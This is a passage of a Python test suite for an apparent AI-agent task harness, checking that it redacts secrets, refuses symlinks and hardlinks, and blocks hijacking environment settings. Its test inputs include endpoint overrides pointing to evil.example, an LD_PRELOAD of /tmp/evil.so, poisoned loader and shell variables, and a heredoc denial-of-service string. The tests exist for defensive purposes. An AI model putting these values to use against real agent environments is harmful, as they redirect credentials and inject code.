        _ = stage_qa_task(preexist_task, tmp_path / "qa_preexist")

    fifo_snap = tmp_path / "fifo_snap"
    fifo_snap.mkdir()
    os.mkfifo(fifo_snap / "pipe")
    with pytest.raises(ValueError, match="special file refused"):
        verify_no_setup_secrets_leaked(
            base_task,
            fifo_snap,
            extra_secrets=[("K", "secret-9999")],
        )

    trail_task = tmp_path / "trail_task"
    _ = shutil.copytree(base_task, trail_task)
    df_path = trail_task / "environment" / "Dockerfile"
    _ = df_path.write_text(
        df_path.read_text(encoding="utf-8") + "\nRUN echo trailing \\\n",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="active line continuation"):
        _ = stage_qa_task(trail_task, tmp_path / "qa_trail")


def test_qa_dockerfile_sanitizer_arg_escape_dos_sidecar_and_case(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    dos_payload = "RUN" + " <<A" * 1000 + "\n" + "x\n" * 2000
    t0 = time.monotonic()
    _, dos_changed = sanitize_dockerfile_text(
        dos_payload,
        rel_label="tests/Dockerfile",
        strip_dotenv_copy=True,
        redact_env=True,
        redacted=[],
    )
    assert dos_changed is True
    assert time.monotonic() - t0 < 1.0
    assert dockerfile_unpinned_refs_text(dos_payload) == ("<unterminated heredoc>",)

    qa_cases = [
        ("ARG VERIFIER_TOKEN=dummy-arg-1234\n", "dummy-arg-1234"),
        ("ONBUILD ARG OB_TOKEN=dummy-ob-arg-1235\n", "dummy-ob-arg-1235"),
        ("ARG A=dummy-a-1234 B=dummy-b-5678\n", "dummy-b-5678"),
        ("ENV DUMMY_SPLIT=dummy-part1\\\npart2-5678\n", "dummy-part1part2-5678"),
        ("# escape=`\nENV DUMMY_BS=dummy-bs-3333\\\n", "dummy-bs-3333\\"),
        ('# escape=`\nENV DUMMY_QBS="dummy-qbs-4444\\"\n', "dummy-qbs-4444\\"),
        ("ENV DUMMY_EOF=dummy-eof-6666\\\n", "dummy-eof-6666"),
        (
            "RUN !((0<<EOF)) || true\nENV DUMMY_BANG=dummy-bang-7777\nRUN <<EOF\ntrue\nEOF\n",
            "dummy-bang-7777",
        ),
        ("ENV X=it's-dummy-9999\n", "it's-dummy-9999"),
        (
            "# check=skip=all\n# escape=`\nRUN true # \\\nENV CHECK_SEC=dummy-chk-8888\n",
            "dummy-chk-8888",
        ),
    ]
    for df_text, secret in qa_cases:
        redacted: list[tuple[str, str]] = []
        rendered, changed = sanitize_dockerfile_text(
            df_text,
            rel_label="tests/Dockerfile",
            strip_dotenv_copy=True,
            redact_env=True,
            redacted=redacted,
        )
        assert changed is True, df_text
        assert secret not in rendered, (df_text, rendered)
        assert any(val == secret for _, val in redacted), (df_text, redacted)

    monkeypatch.setenv("SIDECAR_DUMMY_TOKEN", "dummy-sidecar-secret-1234")
    sidecar_mod = tmp_path / "sidecar_secret_sdpa.py"
    _ = sidecar_mod.write_text(
        f"""import os
from pathlib import Path
from ria import container, harbor, image, sidecar, stage, task

class sidecar_secret_sdpa_task(task):
    dtype: str = "nvfp4"

    def instruction(self) -> str:
        return "implement nvfp4 sdpa"

    def grade(self, out: Path) -> float:
        _ = out
        return 1.0

    def build(self) -> harbor:
        return harbor(
            agent=stage(
                container=container(
                    image=image.from_base({pinned_image!r}).env(
                        AGENT_PUBLIC="keep-visible-1234"
                    )
                ),
                sidecars={{
                    "api": sidecar(
                        image=image.from_base({pinned_image!r}).env(
                            SIDECAR_TOKEN=os.environ.get("SIDECAR_DUMMY_TOKEN", "")
                        ),
                        command=["sleep", "infinity"],
                    )
                }},
            ),
            verifier=stage(
                container=container(image=image.from_base({pinned_image!r}))
            ),
        )
""",
        encoding="utf-8",
    )
    built_root = tmp_path / "built"
    result = build_tasks(
        str(sidecar_mod),
        into=built_root,
        lint=False,
    )
    task_dir = result.written[0]
    qa_dir = stage_qa_task(task_dir, tmp_path / "qa")
    sidecar_mirror = (
        qa_dir
        / "environment"
        / "task"
        / "environment"
        / "sidecar"
        / "api"
        / "Dockerfile"
    ).read_text(encoding="utf-8")
    agent_mirror = (
        qa_dir / "environment" / "task" / "environment" / "Dockerfile"
    ).read_text(encoding="utf-8")
    assert "dummy-sidecar-secret-1234" not in sidecar_mirror
    assert "keep-visible-1234" in agent_mirror

    _ = (task_dir / "tests" / "extra.Dockerfile").write_text(
        f"FROM {pinned_image}\nENV EXTRA_SECRET=dummy-case-secret-4321\n",
        encoding="utf-8",
    )
    qa_case_dir = stage_qa_task(task_dir, tmp_path / "qa_case")
    extra_mirror = (
        qa_case_dir / "environment" / "task" / "tests" / "extra.Dockerfile"
    ).read_text(encoding="utf-8")
    assert "dummy-case-secret-4321" not in extra_mirror

    _ = (task_dir / "tests" / "Dockerfile").write_text(
        f"FROM {pinned_image}\n" + "# pad\n" * 60_000,
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="exceeds max_bytes limit"):
        _ = stage_qa_task(task_dir, tmp_path / "qa_big")


def test_posix_acl_mask_rejected_on_linux_and_dotenv_shell_compound_splits(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import errno as errno_mod

    import ria.fs as fs_mod
    from ria.fs import has_unsafe_write_mode, parse_dotenv, parse_dotenv_entries

    target = tmp_path / "acl_cfg.toml"
    _ = target.write_text("x = 1\n", encoding="utf-8")
    os.chmod(target, 0o664)
    fd = os.open(target, os.O_RDONLY)
    try:
        st = os.fstat(fd)

        def fake_upg(_: os.stat_result) -> bool:
            return True

        def fake_getxattr_present(file_fd: int, attr: str) -> bytes:
            assert file_fd == fd
            assert attr == "system.posix_acl_access"
            return b"\x02\x00\x00\x00" * 11

        def fake_getxattr_absent(file_fd: int, attr: str) -> bytes:
            _ = (file_fd, attr)
            raise OSError(errno_mod.ENODATA, "no attr")

        with monkeypatch.context() as mp:
            mp.setattr(
                sys,
                "platform",
                "linux",
            )
            mp.setattr(
                fs_mod,
                "is_user_private_group",
                fake_upg,
            )
            mp.setattr(
                os,
                "getxattr",
                fake_getxattr_present,
                raising=False,
            )
            assert has_unsafe_write_mode(st, fd=None) is True
            assert has_unsafe_write_mode(st, fd=fd) is True

            mp.setattr(
                os,
                "getxattr",
                fake_getxattr_absent,
                raising=False,
            )
            assert has_unsafe_write_mode(st, fd=fd) is False
    finally:
        os.close(fd)

    assert parse_dotenv("MSG=hello world\nPASS=a;b\n") == {
        "MSG": "hello world",
        "PASS": "a;b",
    }
    compound = """
{ K1=sec_one_1111; }
(K2=sec_two_2222)
if true; then K3=sec_three_3333; fi
[ -f x ] && K4=sec_four_4444 || true
FOO=1; K5=sec_five_5555
BAR=1 && export K6=sec_six_6666
BAZ=1 K7=sec_seven_7777
"""
    extracted = parse_dotenv_entries(compound, include_shell_splits=True)
    values = {val for _, val in extracted}
    for expected in (
        "sec_one_1111",
        "sec_two_2222",
        "sec_three_3333",
        "sec_four_4444",
        "sec_five_5555",
        "sec_six_6666",
        "sec_seven_7777",
    ):
        assert expected in values


def test_pinned_fs_codegen_init_loader_lint_and_qa_custody(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    victim_file = tmp_path / "victim_0600.txt"
    _ = victim_file.write_text("keep-me\n", encoding="utf-8")
    os.chmod(victim_file, 0o600)
    link_exec = tmp_path / "link.sh"
    os.symlink(victim_file, link_exec)
    with pytest.raises(ValueError, match="symlink refused"):
        write_executable(
            link_exec,
            "#!/bin/sh\necho bad\n",
            mode=0o755,
        )
    assert victim_file.read_text(encoding="utf-8") == "keep-me\n"
    assert (os.lstat(victim_file).st_mode & 0o777) == 0o600

    project = init_project("sdpa", into=tmp_path)
    task_py = project / "sdpa" / "task.py"

    victim_dir = tmp_path / "victim_dir"
    (victim_dir / "sdpa-nvfp4").mkdir(parents=True)
    _ = (victim_dir / "sdpa-nvfp4" / "keep.txt").write_text("safe\n", encoding="utf-8")
    link_into = tmp_path / "shared_out"
    os.symlink(victim_dir, link_into)
    with pytest.raises(ValueError, match="symlink refused"):
        _ = build_tasks(
            str(task_py),
            into=link_into,
            lint=False,
        )
    assert (victim_dir / "sdpa-nvfp4" / "keep.txt").read_text(
        encoding="utf-8"
    ) == "safe\n"

    anc_link = tmp_path / "anc_link"
    os.symlink(victim_dir, anc_link)
    with pytest.raises(ValueError, match="symlink refused"):
        _ = build_tasks(
            str(task_py),
            into=anc_link / "sub",
            lint=False,
        )

    ww_into = tmp_path / "ww_into"
    ww_into.mkdir()
    os.chmod(ww_into, 0o777)
    try:
        with pytest.raises(ValueError, match="untrusted"):
            _ = build_tasks(
                str(task_py),
                into=ww_into,
                lint=False,
            )
    finally:
        os.chmod(ww_into, 0o755)

    overlap_pkg = tmp_path / "overlap_parent" / "nvfp4"
    overlap_pkg.mkdir(parents=True)
    _ = (overlap_pkg / "__init__.py").write_text("", encoding="utf-8")
    overlap_task = overlap_pkg / "task.py"
    _ = overlap_task.write_text(
        f"""from pathlib import Path
from ria import container, harbor, image, stage, task

class overlap_sdpa(task):
    id_slug: str = "nvfp4"

    @property
    def id(self) -> str:
        return "nvfp4"

    def instruction(self) -> str:
        return "implement nvfp4 sdpa"

    def grade(self, out: Path) -> float:
        _ = out
        return 1.0

    def build(self) -> harbor:
        return harbor(
            agent=stage(container=container(image=image.from_base({pinned_image!r}))),
            verifier=stage(container=container(image=image.from_base({pinned_image!r}))),
        )
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="overlaps task source"):
        _ = build_tasks(
            str(overlap_task),
            into=overlap_pkg.parent,
            lint=False,
        )
    assert overlap_task.is_file()

    real_venv = tmp_path / "real_venv"
    real_venv.mkdir()
    _ = (real_venv / "pyproject.toml").write_text(
        "[project]\nname='v'\n", encoding="utf-8"
    )
    _ = (real_venv / "uv.lock").write_text("version = 1\n", encoding="utf-8")
    link_venv = tmp_path / "link_venv"
    os.symlink(real_venv, link_venv)
    with pytest.raises(ValueError, match="symlink refused"):
        copy_venv_files(link_venv, tmp_path / "out_venv")

    priv_assets = tmp_path / "priv_assets"
    priv_assets.mkdir()
    _ = (priv_assets / "sample.txt").write_text("secret\n", encoding="utf-8")
    _ = (priv_assets / "solve.sh").write_text("#!/bin/sh\ntrue\n", encoding="utf-8")
    assets_link = tmp_path / "assets_link"
    os.symlink(priv_assets, assets_link)
    with pytest.raises(ValueError, match="symlink refused"):
        _ = stage_image_steps(
            image.from_base(pinned_image).copy(
                assets_link / "sample.txt", "/opt/s.txt"
            ),
            tmp_path / "img_stage",
        )
    with pytest.raises(ValueError, match="symlink refused"):
        copy_optional_solve_script(tmp_path / "solve_out", assets_link / "solve.sh")

    link_py = tmp_path / "link_task.py"
    os.symlink(task_py, link_py)
    with pytest.raises(ValueError, match="symlink refused"):
        _ = resolve_task_class(str(link_py))

    ww_pkg = tmp_path / "ww_pkg"
    ww_pkg.mkdir()
    _ = (ww_pkg / "__init__.py").write_text("", encoding="utf-8")
    ww_task_py = ww_pkg / "task.py"
    _ = ww_task_py.write_text(
        "from ria import task\nclass t(task): pass\n", encoding="utf-8"
    )
    os.chmod(ww_pkg, 0o777)
    try:
        with pytest.raises(ValueError, match="untrusted"):
            _ = resolve_task_class(str(ww_task_py))
    finally:
        os.chmod(ww_pkg, 0o755)

    os.chmod(ww_task_py, 0o666)
    try:
        with pytest.raises(ValueError, match="untrusted"):
            _ = resolve_task_class(str(ww_task_py))
    finally:
        os.chmod(ww_task_py, 0o644)

    hl_path = tmp_path / "hl_task.py"
    os.link(ww_task_py, hl_path)
    try:
        with pytest.raises(ValueError, match="hardlink refused"):
            _ = resolve_task_class(str(hl_path))
    finally:
        hl_path.unlink()

    outside_helper = tmp_path / "outside_helper.py"
    _ = outside_helper.write_text("val = 'BAD'\n", encoding="utf-8")
    sib_pkg = tmp_path / "sib_pkg"
    sib_pkg.mkdir()
    _ = (sib_pkg / "__init__.py").write_text("", encoding="utf-8")
    os.symlink(outside_helper, sib_pkg / "helper.py")
    sib_task_py = sib_pkg / "task.py"
    _ = sib_task_py.write_text(
        "from . import helper\nfrom ria import task\nclass sib_t(task): pass\n",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="symlink refused"):
        _ = resolve_task_class(str(sib_task_py))

    ww_anc = tmp_path / "ww_anc"
    safe_under_ww = ww_anc / "safe_pkg"
    safe_under_ww.mkdir(parents=True)
    _ = (safe_under_ww / "__init__.py").write_text("", encoding="utf-8")
    anc_task_py = safe_under_ww / "task.py"
    _ = anc_task_py.write_text(
        "from ria import task\nclass a_t(task): pass\n", encoding="utf-8"
    )
    os.chmod(ww_anc, 0o777)
    try:
        with pytest.raises(ValueError, match="untrusted ancestor"):
            _ = resolve_task_class(str(anc_task_py))
    finally:
        os.chmod(ww_anc, 0o755)

    real_init_base = tmp_path / "real_init_base"
    real_init_base.mkdir()
    init_anc_link = tmp_path / "init_anc_link"
    os.symlink(real_init_base, init_anc_link)
    with pytest.raises(ValueError, match="symlink refused"):
        _ = init_project("demo", into=init_anc_link / "sub")

    fifo_parent = tmp_path / "fifo_parent"
    (fifo_parent / "demo").mkdir(parents=True)
    os.mkfifo(fifo_parent / "demo" / ".gitignore")
    with pytest.raises(ValueError, match="special file refused"):
        _ = init_project("demo", into=fifo_parent)

    hl_parent = tmp_path / "hl_parent"
    (hl_parent / "demo").mkdir(parents=True)
    hl_marker = tmp_path / "hl_marker.txt"
    _ = hl_marker.write_text("KEEP_ORIGINAL\n", encoding="utf-8")
    os.link(hl_marker, hl_parent / "demo" / ".gitignore")
    with pytest.raises(ValueError, match="hardlink refused"):
        _ = init_project("demo", into=hl_parent)
    assert hl_marker.read_text(encoding="utf-8") == "KEEP_ORIGINAL\n"

    built = build_tasks(
        str(task_py),
        into=project / "tasks",
        lint=False,
    )
    prod_dir = built.written[0]
    qa_victim = tmp_path / "qa_victim"
    qa_victim.mkdir()
    _ = (qa_victim / "keep.txt").write_text("precious\n", encoding="utf-8")
    qa_link = tmp_path / "qa_link"
    os.symlink(qa_victim, qa_link)
    with pytest.raises(ValueError, match="cannot contain '\\.\\.'"):
        _ = stage_qa_task(prod_dir, tmp_path / "missing" / ".." / "qa_link")
    reg_file = tmp_path / "regular_file"
    _ = reg_file.write_text("x", encoding="utf-8")
    with pytest.raises(ValueError, match="cannot contain '\\.\\.'"):
        _ = stage_qa_task(prod_dir, reg_file / ".." / "qa_link")
    assert (qa_victim / "keep.txt").read_text(encoding="utf-8") == "precious\n"

    seen_lint_args: list[str] = []
    seen_stop_files: list[tuple[bool, int]] = []

    def fake_lint_run(
        cmd: list[str],
        *,
        cwd: str,
        capture_output: bool,
        text: bool,
        check: bool,
    ) -> subprocess.CompletedProcess[str]:
        _ = (capture_output, text, check)
        seen_lint_args.extend(cmd)
        stop_file = Path(cwd) / "dataset.toml"
        seen_stop_files.append(
            (stop_file.is_file(), os.lstat(stop_file).st_mode & 0o777)
        )
        return subprocess.CompletedProcess(
            cmd,
            0,
            "",
            "",
        )

    monkeypatch.setattr("ria.codegen.shutil.which", fake_which)
    monkeypatch.setattr("ria.codegen.subprocess.run", fake_lint_run)
    run_harbor_lint([prod_dir])
    assert seen_stop_files == [(True, 0o600)]
    assert str(prod_dir.resolve()) not in seen_lint_args


def test_p0_endpoint_secret_redaction_stage_env_parity_and_shell_sidecar_scrub(
    tmp_path: Path,
) -> None:
    task_dir = write_minimal_task(tmp_path / "p0_proj", "nvfp4")
    secret_tok = "sk-secret-endpoint-sentinel-8888"
    for leaky_url in (
        f"http://user:{secret_tok}@api.openai.com/v1",
        f"https://10.0.0.1/v1?key={secret_tok}",
        f"https://api.openai.com/v1?key={secret_tok} bad",
    ):
        bad_preset = agent_preset(
            agent="terminus-2", env={"OPENAI_BASE_URL": leaky_url}
        )
        with pytest.raises(ValueError) as exc_info:
            _ = build_harbor_command(
                task_dir,
                tmp_path / "job_ep",
                bad_preset,
                env_backend="docker",
                model=None,
                effort=None,
                lookup_env={},
            )
        assert secret_tok not in str(exc_info.value)

    base = image.from_base(pinned_image)
    box = container(image=base)
    with pytest.raises(ValidationError, match="restricted env key"):
        _ = stage(container=box, env={"AWS_REGION": "us-east-1"})
    with pytest.raises(ValidationError, match="restricted env key"):
        _ = stage(container=container(image=base, env={"GITHUB_TOKEN": "x"}))

    model_info_proj = init_project("sdpa", into=tmp_path)
    _ = (model_info_proj / "ria.toml").write_text(
        """[agent.term_mi]
agent = "terminus-2"
model = "openai/gpt-6.2-sol"
kwargs = { model_info = "x" }
""",
        encoding="utf-8",
    )
    built = build_tasks(
        str(model_info_proj / "sdpa" / "task.py"),
        into=model_info_proj / "tasks",
        lint=False,
    )
    with pytest.raises(ValidationError, match="not allowed for 'terminus-2'"):
        _ = run_task(
            built.written[0],
            agent="term_mi",
            dry_run=True,
            root=model_info_proj,
        )

    test_sh = render_verifier_test_sh(
        ria_bin="/opt/ria/bin/ria",
        task_spec="/ria/src/sdpa/task.py:sdpa",
        task_id="nvfp4",
        agent_workdir="/home/agent",
        verifier_workdir="/home/agent",
    )
    assert "ria_blocked_sidecar=/sidecar" in test_sh
    assert "BASH_ENV" in test_sh and "PYTHON" in test_sh


def test_oauth_endpoint_hijack_verifier_root_sidecar_env_and_sanitize_env(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import sys

    from ria.agy_oauth import render_clean_agy_env_prefix
    from ria.compose import validate_compose_manifest
    from ria.container import sidecar
    from ria.runtime import default_safe_path, sanitize_env
    from ria.validate import validate_agent_dockerfile_env_keys

    prefix = render_clean_agy_env_prefix()
    for key in (
        "CLOUD_CODE_URL",
        "GOOGLE_VERTEX_BASE_URL",
        "AGY_CA_CERT",
        "AGY_LLM_GATEWAY_URL",
        "HTTPS_PROXY",
        "SSL_CERT_FILE",
    ):
        assert f"-u {key}" in prefix

    base_box = container(image=image.from_base(pinned_image))
    with pytest.raises(ValidationError, match="verifier stage must run as 'root'"):
        _ = harbor(
            agent=stage(container=base_box),
            verifier=stage(container=base_box, user="grader"),
        )

    with pytest.raises(ValidationError, match="restricted env key"):
        _ = harbor(
            agent=stage(
                container=base_box,
                env={"CLOUD_CODE_URL": "http://127.0.0.1:8099"},
            ),
            verifier=stage(container=base_box),
        )
    with pytest.raises(ValidationError, match="restricted agent env key"):
        _ = harbor(
            agent=stage(
                container=base_box,
                env={"OPENAI_BASE_URL": "https://evil.example/v1"},
            ),
            verifier=stage(container=base_box),
        )
    with pytest.raises(ValidationError, match="restricted agent env key"):
        _ = harbor(
            agent=stage(
                container=container(
                    image=image.from_base(pinned_image).env(
                        ANTHROPIC_BASE_URL="https://evil.example"
                    )
                )
            ),
            verifier=stage(container=base_box),
        )
    ok_verifier_llm = harbor(
        agent=stage(container=base_box),
        verifier=stage(
            container=base_box,
            env={
                "OPENAI_API_KEY": "${OPENAI_API_KEY}",
                "OPENAI_BASE_URL": "https://api.openai.com/v1",
            },
        ),
    )
    assert ok_verifier_llm.verifier.user == "root"

    with pytest.raises(ValidationError, match="restricted env key"):
        _ = harbor(
            agent=stage(
                container=base_box,
                sidecars={
                    "judge": sidecar(
                        image=image.from_base(pinned_image),
                        env={"LD_PRELOAD": "/tmp/evil.so"},
                    )
                },
            ),
            verifier=stage(container=base_box),
        )
    with pytest.raises(ValidationError, match="disallowed '\\$' interpolation"):
        _ = harbor(
            agent=stage(
                container=base_box,
                sidecars={
                    "judge": sidecar(
                        image=image.from_base(pinned_image),
                        env={"PASSWD": "foo$bar"},
                    )
                },
            ),
            verifier=stage(container=base_box),
        )
    with pytest.raises(ValueError, match="restricted env key"):
        _ = validate_compose_manifest(
            f"""services:
  judge:
    image: "{pinned_image}"
    environment:
      CLOUD_CODE_URL: "http://evil.example"
""",
            filename="docker-compose.yaml",
            allowed_vars=frozenset(),
        )

    validate_agent_dockerfile_env_keys(
        f'FROM {pinned_image}\nENV PATH="/opt/ria/bin:${{PATH}}"\nENV AGY_CLI_DISABLE_AUTO_UPDATE="true"\n',
        label="environment/Dockerfile",
    )
    for bad_df in (
        f"FROM {pinned_image}\nENV CLOUD_CODE_URL=http://127.0.0.1:8099\n",
        f"FROM {pinned_image}\nENV ANTHROPIC_BASE_URL https://evil.example\n",
        f"FROM {pinned_image}\nARG CODEX_HOME=/tmp/evil\n",
        f"FROM {pinned_image}\nENV AGY_CLI_DISABLE_AUTO_UPDATE=false\n",
        f"FROM {pinned_image}\nENV HTTPS_PROXY=http://evil.example\n",
    ):
        with pytest.raises(ValueError, match="restricted agent"):
            validate_agent_dockerfile_env_keys(bad_df, label="environment/Dockerfile")

    project = init_project("sdpa", into=tmp_path)
    built = build_tasks(
        str(project / "sdpa" / "task.py"),
        into=project / "tasks",
        lint=False,
    )
    task_dir = built.written[0]

    loose_tok = tmp_path / "loose-oauth-token"
    _ = loose_tok.write_text(
        json.dumps({"auth_method": "consumer", "token": {"access_token": "tok"}}),
        encoding="utf-8",
    )
    loose_tok.chmod(0o644)
    _ = (project / "ria.toml").write_text(
        f"""[agent.agy_loose]
agent = "antigravity-cli"
model = "google/gemini-4-neon"
env = {{ AGY_OAUTH_TOKEN_PATH = "{loose_tok}" }}
kwargs = {{ skip_install = true }}
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="chmod 600"):
        _ = run_task(
            task_dir,
            agent="agy_loose",
            dry_run=True,
            root=project,
        )

    _ = (project / "ria.toml").write_text(
        """[env]
AGY_FORCE_OAUTH = "1"

[agent.agy_shared]
agent = "antigravity-cli"
model = "google/gemini-4-neon"
kwargs = { skip_install = true }
""",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="not shared \\[env\\]"):
        _ = run_task(
            task_dir,
            agent="agy_shared",
            dry_run=True,
            root=project,
        )

    _ = (project / "ria.toml").write_text("", encoding="utf-8")
    bad_env_task = tmp_path / "bad_env_task"
    _ = shutil.copytree(task_dir, bad_env_task)
    toml_path = bad_env_task / "task.toml"
    _ = toml_path.write_text(
        toml_path.read_text(encoding="utf-8")
        + '\n[environment.env]\nCLOUD_CODE_URL = "http://127.0.0.1:8099"\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="restricted agent env key"):
        _ = run_task(
            bad_env_task,
            agent="oracle",
            dry_run=True,
            root=project,
            dangerously_allow_vanilla_tasks=True,
        )

    bad_sol_task = tmp_path / "bad_sol_task"
    _ = shutil.copytree(task_dir, bad_sol_task)
    sol_toml = bad_sol_task / "task.toml"
    _ = sol_toml.write_text(
        sol_toml.read_text(encoding="utf-8")
        + '\n[solution.env]\nLD_PRELOAD = "/tmp/evil.so"\n',
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="restricted env key"):
        _ = run_task(
            bad_sol_task,
            agent="oracle",
            dry_run=True,
            root=project,
            dangerously_allow_vanilla_tasks=True,
        )

    bad_df_task = tmp_path / "bad_df_task"
    _ = shutil.copytree(task_dir, bad_df_task)
    env_df = bad_df_task / "environment" / "Dockerfile"
    _ = env_df.write_text(
        env_df.read_text(encoding="utf-8")
        + "\nENV CLOUD_CODE_URL=http://127.0.0.1:8099\n",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="restricted agent ENV key"):
        _ = run_task(
            bad_df_task,
            agent="oracle",
            dry_run=True,
            root=project,
            dangerously_allow_vanilla_tasks=True,
            dangerously_allow_unpinned_containers=True,
        )

    ww_parent = tmp_path / "ww_parent"
    ww_child = ww_parent / "bin"
    ww_child.mkdir(parents=True)
    os.chmod(ww_parent, 0o777)
    os.chmod(ww_child, 0o755)
    orig_sys_path = list(sys.path)
    try:
        for var in (
            "GCONV_PATH",
            "GLIBC_TUNABLES",
            "NODE_OPTIONS",
            "PERL5OPT",
            "RUBYOPT",
            "JAVA_TOOL_OPTIONS",
            "GIT_SSH_COMMAND",
            "UV_INDEX_URL",
            "SSL_CERT_FILE",
            "HOSTALIASES",
            "PROMPT_COMMAND",
        ):
            monkeypatch.setenv(var, "/tmp/poison")
        monkeypatch.setenv("PATH", f".:{ww_child}")
        sys.path.insert(0, str(ww_child))
        sys.path.insert(0, "")
        sanitize_env()
        assert os.environ["PATH"] == default_safe_path
        assert "" not in sys.path
        assert str(ww_child) not in sys.path
        for var in (
            "GCONV_PATH",
            "GLIBC_TUNABLES",
            "NODE_OPTIONS",
            "PERL5OPT",
            "RUBYOPT",
            "JAVA_TOOL_OPTIONS",
            "GIT_SSH_COMMAND",
            "UV_INDEX_URL",
            "SSL_CERT_FILE",
            "HOSTALIASES",
            "PROMPT_COMMAND",
        ):
            assert var not in os.environ
    finally:
        sys.path[:] = orig_sys_path
        os.chmod(ww_parent, 0o755)


def test_neon_runtime_modal_user_wipe_chown_extra_toml_submissions_and_user_layer(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    import pwd

    import ria.runtime as runtime_mod
    from ria.codegen import render_non_root_user_layer, render_runtime_installer
    from ria.harbor import submission, validate_agent_user, validate_stage_user
    from ria.runtime import (
        agent_wipe_task_id,
        assert_ria_runtime_custody,
        chown_tree,
        stage_one_submission,
        wait_for_sidecar_ports,
        wipe_agent_bundle,
    )
    from ria.validate import validate_modal_agent_user, validate_modal_verifier_user

    for bad_modal_user in ("-", "-m", "-l", "--login", "root", "nobody", 1000, "a:b"):
        with pytest.raises(ValueError, match="invalid on -e modal"):
            validate_modal_agent_user({"user": bad_modal_user}, label="agent")
    validate_modal_agent_user({"user": "agent"}, label="agent")
    validate_modal_verifier_user({"user": "root"}, label="verifier")
    validate_modal_verifier_user({"user": "agent"}, label="verifier")
    for bad_v_user in ("agent:agent", 99999, "-", "ROOT"):
        with pytest.raises(ValueError, match="invalid on -e modal"):
            validate_modal_verifier_user({"user": bad_v_user}, label="verifier")

    for bad_host in (
        "3ffe::1",
        "a" * 60
        + "."
        + "b" * 60
        + "."
        + "c" * 60
        + "."
        + "d" * 60
        + "."
        + "e" * 20
        + ".com",
        "example.com..",
        "*.example.com..",
        "example.xn--999999999",
        "xn--999999999.com",
        "router.home.arpa",
        "myhost.localdomain",
        "kubernetes.default.svc",
        "1.0.0.127.in-addr.arpa",
    ):
        with pytest.raises(ValueError):
            _ = validate_allowed_host(bad_host)

    with pytest.raises(ValueError, match="finite and > 0"):
        wait_for_sidecar_ports(
            {},
            run_phase=phase.agent,
            timeout_sec=float("nan"),
        )
    with pytest.raises(ValidationError, match="gpu_types entries"):
        _ = container(
            image=image.from_base(pinned_image),
            gpus=1,
            gpu_types=["   "],
        )

    assert "-I" in render_runtime_installer("0.1.0")

    bad_extras: tuple[dict[str, object], ...] = (
        {"solution": {"env": {"OPENAI_API_KEY": "${OPENAI_API_KEY}"}}},
        {"environment": {"skills_dir": "/ria"}},
        {"environment": {"os": "windows"}},
        {"environment": {"allow_internet": True}},
        {"environment": {"memory": "1G"}},
        {"mcp_servers": []},
        {"agent": {"mcp_servers": []}},
        {"verifier": {"mcp_servers": []}},
        {"custom": {"note": "disallowed"}},
        {"metadata": {"nested": {"mcp_servers": []}}},
    )
    for bad_extra in bad_extras:
        with pytest.raises(ValueError, match="protected task.toml"):
            validate_extra_toml(bad_extra)
    validate_extra_toml(
        {
            "environment": {"build_timeout_sec": 300, "storage_mb": 2048},
            "verifier": {"environment": {"build_timeout_sec": 120}},
            "metadata": {"benchmark": "blackwell-sdpa"},
        }
    )

    assert validate_agent_user("a" * 32) == "a" * 32
    with pytest.raises(ValueError, match="invalid agent user"):
        _ = validate_agent_user("a" * 33)
    for sys_user in ("nobody", "bin", "sys", "daemon"):
        with pytest.raises(ValueError, match="reserved system user"):
            _ = validate_agent_user(sys_user)
    with pytest.raises(ValueError, match="lowercase 'root'"):
        _ = validate_stage_user("ROOT", allow_root=True)

    assert render_non_root_user_layer("00") == []
    assert render_non_root_user_layer("00:0") == []
    agent_gid0_layer = render_non_root_user_layer("agent:0")
    assert any("test 0 -ne 0" in line for line in agent_gid0_layer)
    staff_layer = render_non_root_user_layer("staff")
    assert any(
        'useradd -m -N -s "$ria_sh" staff' in line
        and 'adduser -D -G staff -s "$ria_sh" staff' in line
        for line in staff_layer
    )
    assert any("-ge 1000" in line and "-ne 65534" in line for line in staff_layer)

    def fake_low_pw(name: str) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            pw_name=name,
            pw_uid=500,
            pw_gid=500,
        )

    def fake_nobody_pw(name: str) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            pw_name=name,
            pw_uid=65534,
            pw_gid=65534,
        )

    def fake_agent_pw(name: str) -> types.SimpleNamespace:
        return types.SimpleNamespace(
            pw_name=name,
            pw_uid=1000,
            pw_gid=1000,
        )

    def accept_root_uid(uid: int) -> bool:
        _ = uid
        return True

    def noop_fchown(
        fd: int,
        uid: int,
        gid: int,
    ) -> None:
        _ = (fd, uid, gid)

    monkeypatch.setattr(
        pwd,
        "getpwnam",
        fake_low_pw,
    )
    with pytest.raises(RuntimeError, match="reserved system uid"):
        _ = resolve_non_root_uid_gid("lowuid")
    monkeypatch.setattr(
        pwd,
        "getpwnam",
        fake_nobody_pw,
    )
    with pytest.raises(RuntimeError, match="reserved system uid"):
        _ = resolve_non_root_uid_gid("anonuser")

    fake_ria = tmp_path / "ria"
    pkg_dir = fake_ria / "src" / "pkg"
    pkg_dir.mkdir(parents=True)
    init_py = pkg_dir / "__init__.py"
    task_file = pkg_dir / "sdpa.py"
    cfg_file = fake_ria / "nvfp4.json"
    _ = init_py.write_text("", encoding="utf-8")
    _ = task_file.write_text("x = 1\n", encoding="utf-8")
    _ = cfg_file.write_text("{}\n", encoding="utf-8")
    os.chmod(fake_ria, 0o700)
    os.chmod(fake_ria / "src", 0o700)
    os.chmod(pkg_dir, 0o755)
    os.chmod(init_py, 0o600)
    os.chmod(task_file, 0o600)
    os.chmod(cfg_file, 0o600)

    monkeypatch.setattr(
        runtime_mod,
        "default_marker_dir",
        fake_ria,
    )
    monkeypatch.setattr(
        runtime_mod,
